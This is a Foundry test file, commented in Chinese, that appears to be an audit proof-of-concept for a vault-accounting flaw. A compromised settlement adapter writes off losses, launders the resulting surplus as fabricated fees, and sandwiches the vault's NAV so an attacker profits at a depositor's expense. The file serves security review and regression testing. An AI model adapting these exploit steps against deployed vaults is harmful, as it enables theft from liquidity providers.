// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { Test } from "forge-std/Test.sol";
import { IERC20 } from "openzeppelin-contracts/contracts/token/ERC20/IERC20.sol";

import { LaneVault4626 } from "../../src_fixed/LaneVault4626.sol";
import { MockERC20 } from "../mocks/MockERC20.sol";

/// @title POC TM-04 / TM-13 — 历史盈余"洗白"为本次结算收入
/// @notice 前提（TM-13 的信任假设失效面）：`SETTLEMENT_ROLE` 持有者 = 适配器，
///         其判定完全来自跨链消息。这里把适配器当作被控/恶意的结算源建模。
///
/// @dev 三个用例逐层递进：
///        1. 最小路径：写损制造盈余 → 用盈余"支付"一笔伪造费用，全程零代币流入。
///        2. 闭环套利：写损压低 NAV → 外部资金在低估价位入场 → 用盈余把 NAV 记回来 → 赎回套利。
///        3. 变现：把洗白的盈余通过 `protocolFeeBps` 转成治理可提取的协议费。
///
///      现状预期全部 GREEN。修复后应转 RED。
contract POC_TM_04_TM_13_SurplusLaundering is Test {
  LaneVault4626 internal vault;
  MockERC20 internal asset;

  /// @dev 扮演 SETTLEMENT_ROLE 持有者（生产中是 LaneSettlementAdapter）
  address internal constant ADAPTER = address(0xADA97E5);
  address internal constant VICTIM = address(0xB0B);
  address internal constant ATTACKER = address(0xA77ACC);

  uint256 internal constant VICTIM_DEP = 100_000e18;
  uint256 internal constant WRITE_OFF = 60_000e18; // 写损规模（上限即利用率 60%）

  bytes32 internal constant R_LOSS = keccak256("TM04-route-loss");
  bytes32 internal constant F_LOSS = keccak256("TM04-fill-loss");
  bytes32 internal constant R_FEE = keccak256("TM04-route-fee");
  bytes32 internal constant F_FEE = keccak256("TM04-fill-fee");
  bytes32 internal constant R_FEE2 = keccak256("TM04-route-fee2");
  bytes32 internal constant F_FEE2 = keccak256("TM04-fill-fee2");

  function setUp() public {
    asset = new MockERC20("Mock LINK", "mLINK");
    vault = new LaneVault4626(IERC20(address(asset)), "Lane Vault LP", "lvLP", 2 days, address(this));

    vault.setPauseFlags(false, false, false);
    vault.setSettlementAdapter(ADAPTER);

    asset.mint(VICTIM, VICTIM_DEP);
    vm.prank(VICTIM);
    asset.approve(address(vault), type(uint256).max);
    vm.prank(VICTIM);
    vault.deposit(VICTIM_DEP, VICTIM);

    asset.mint(ATTACKER, 200_000e18);
    vm.prank(ATTACKER);
    asset.approve(address(vault), type(uint256).max);
  }

  /* ------------------------------------------------------------------ */
  /*                              helpers                               */
  /* ------------------------------------------------------------------ */

  function _acct() internal view returns (uint256) {
    return vault.freeLiquidityAssets() + vault.reservedLiquidityAssets() + vault.inFlightLiquidityAssets();
  }

  function _surplus() internal view returns (uint256) {
    uint256 bal = asset.balanceOf(address(vault));
    uint256 acct = _acct();
    return bal > acct ? bal - acct : 0;
  }

  function _openFill(bytes32 routeId, bytes32 fillId, uint256 amount) internal {
    vault.reserveLiquidity(routeId, amount, uint64(block.timestamp + 1 days));
    vault.executeFill(routeId, fillId, amount);
  }

  /// @dev 制造盈余：全额写损且不回收任何代币 → 代币不出库，会计下调
  function _writeOff(bytes32 routeId, bytes32 fillId, uint256 principal) internal {
    _openFill(routeId, fillId, principal);
    vm.prank(ADAPTER);
    vault.reconcileSettlementLoss(fillId, principal, 0);
  }

  /* ------------------------------------------------------------------ */
  /* 用例 1：盈余可以直接"支付"一笔从未到账的结算费用                     */
  /* ------------------------------------------------------------------ */

  function test_POC_TM04_surplusPaysFabricatedFee() public {
    uint256 balStart = asset.balanceOf(address(vault));

    _writeOff(R_LOSS, F_LOSS, WRITE_OFF);

    uint256 surplus = _surplus();
    emit log_named_uint("vault balance           ", asset.balanceOf(address(vault)));
    emit log_named_uint("accounted buckets       ", _acct());
    emit log_named_uint("surplus (balance-acct)  ", surplus);
    assertEq(surplus, WRITE_OFF, "write-off leaves unaccounted tokens behind");
    assertLt(vault.totalAssets(), balStart, "NAV written down on paper only");

    // 重新开一笔垫付（利用率 60% 上限内），然后声明一笔等于盈余的费用
    _openFill(R_FEE, F_FEE, 24_000e18);

    uint256 balBefore = asset.balanceOf(address(vault));
    uint256 acctBefore = _acct();

    vm.prank(ADAPTER);
    vault.reconcileSettlementSuccess(F_FEE, 24_000e18, surplus); // fee 无任何新代币支撑

    uint256 balAfter = asset.balanceOf(address(vault));
    uint256 acctAfter = _acct();
    emit log_named_uint("balance delta           ", balAfter - balBefore);
    emit log_named_uint("accounted delta         ", acctAfter - acctBefore);

    assertEq(balAfter, balBefore, "ZERO tokens entered the vault");
    assertEq(acctAfter, balAfter, "accounting re-closed using a fabricated fee");
    assertEq(vault.badDebtReserveAssets(), surplus / 10, "10% of fabricated fee parked as bad-debt reserve");
    assertEq(vault.settledFeesEarnedAssets(), (surplus * 9) / 10, "90% booked as earned fees");
  }

  /* ------------------------------------------------------------------ */
  /* 用例 2：闭环 —— 写损压低 NAV → 低估入场 → 记回 NAV → 赎回套利        */
  /* ------------------------------------------------------------------ */

  function test_POC_TM04_TM12_closedLoop_navSandwich() public {
    // 1) 凭空写损 60k：NAV 100k → 40k，代币一枚不出库（TM-12）
    _writeOff(R_LOSS, F_LOSS, WRITE_OFF);
    uint256 navAfterLoss = vault.totalAssets();
    assertEq(navAfterLoss, VICTIM_DEP - WRITE_OFF, "NAV marked down by the full write-off");

    // 2) 攻击者在被压低的价格上入场
    uint256 atkDeposit = 40_000e18;
    vm.prank(ATTACKER);
    vault.deposit(atkDeposit, ATTACKER);
    uint256 atkShares = vault.balanceOf(ATTACKER);

    // 3) 用盈余把 60k "结算收入" 记回来（无任何新代币）
    uint256 surplus = _surplus();
    emit log_named_uint("surplus before restore  ", surplus);
    _openFill(R_FEE, F_FEE, 48_000e18);
    vm.prank(ADAPTER);
    vault.reconcileSettlementSuccess(F_FEE, 48_000e18, surplus);

    // 4) 按恢复后的 NAV 赎回
    //    注意：`redeem(全部份额)` 会因 maxRedeem 里的 convertToShares 向下取整而差 1 wei 级 dust
    //    （独立观察点，见 HOLD/TM-02），因此按 maxRedeem 取整退出。
    uint256 atkBalBefore = asset.balanceOf(ATTACKER);
    uint256 redeemable = vault.maxRedeem(ATTACKER);
    vm.prank(ATTACKER);
    vault.redeem(redeemable, ATTACKER, ATTACKER);
    uint256 received = asset.balanceOf(ATTACKER) - atkBalBefore;
    uint256 profit = received - atkDeposit; // 净收益 = 赎回所得 − 本金

    uint256 victimNav = vault.previewRedeem(vault.balanceOf(VICTIM));
    emit log_named_uint("attacker shares         ", atkShares);
    emit log_named_uint("attacker deposited      ", atkDeposit);
    emit log_named_uint("attacker received       ", received);
    emit log_named_uint("attacker net profit     ", profit);
    emit log_named_uint("victim NAV remaining    ", victimNav);

    assertGt(profit, 0, "attacker exits with more than they put in");
    assertApproxEqRel(profit, 30_000e18, 2e16, "profit ~= half the write-off (pro-rata split)");
    assertApproxEqRel(victimNav, 70_000e18, 2e16, "victim NAV permanently reduced");

    // 代币守恒：攻击者带走后，金库余额恰好只剩受害者的可赎回额（外加 1 wei 级 dust）
    assertApproxEqRel(asset.balanceOf(address(vault)), victimNav, 2e16, "attacker's exit leaves only the victim's claim");
  }

  /* ------------------------------------------------------------------ */
  /* 用例 3：洗白的盈余 → 治理可提取的协议费（真实代币出库）             */
  /* ------------------------------------------------------------------ */

  function test_POC_TM04_surplusBecomesClaimableProtocolFee() public {
    // 治理把协议费率设为 5%（上限内），使被洗白的费用可被提取
    vault.setPolicy(1000, 6000, 2000, 500, 1000);

    _writeOff(R_LOSS, F_LOSS, WRITE_OFF);
    uint256 surplus = _surplus();

    _openFill(R_FEE2, F_FEE2, 24_000e18);
    vm.prank(ADAPTER);
    vault.reconcileSettlementSuccess(F_FEE2, 24_000e18, surplus);

    uint256 accrued = vault.protocolFeeAccruedAssets();
    emit log_named_uint("protocol fee accrued    ", accrued);
    assertEq(accrued, (surplus * 500) / 10_000, "5% of fabricated fee becomes claimable revenue");

    uint256 govBalBefore = asset.balanceOf(address(this));
    vault.claimProtocolFees(address(this), accrued); // GOVERNANCE_ROLE = this test
    uint256 received = asset.balanceOf(address(this)) - govBalBefore;

    emit log_named_uint("governance received     ", received);
    assertEq(received, accrued, "fabricated fee converted into real, claimable tokens");
    assertEq(vault.protocolFeeAccruedAssets(), 0, "accrual cleared");
  }
}
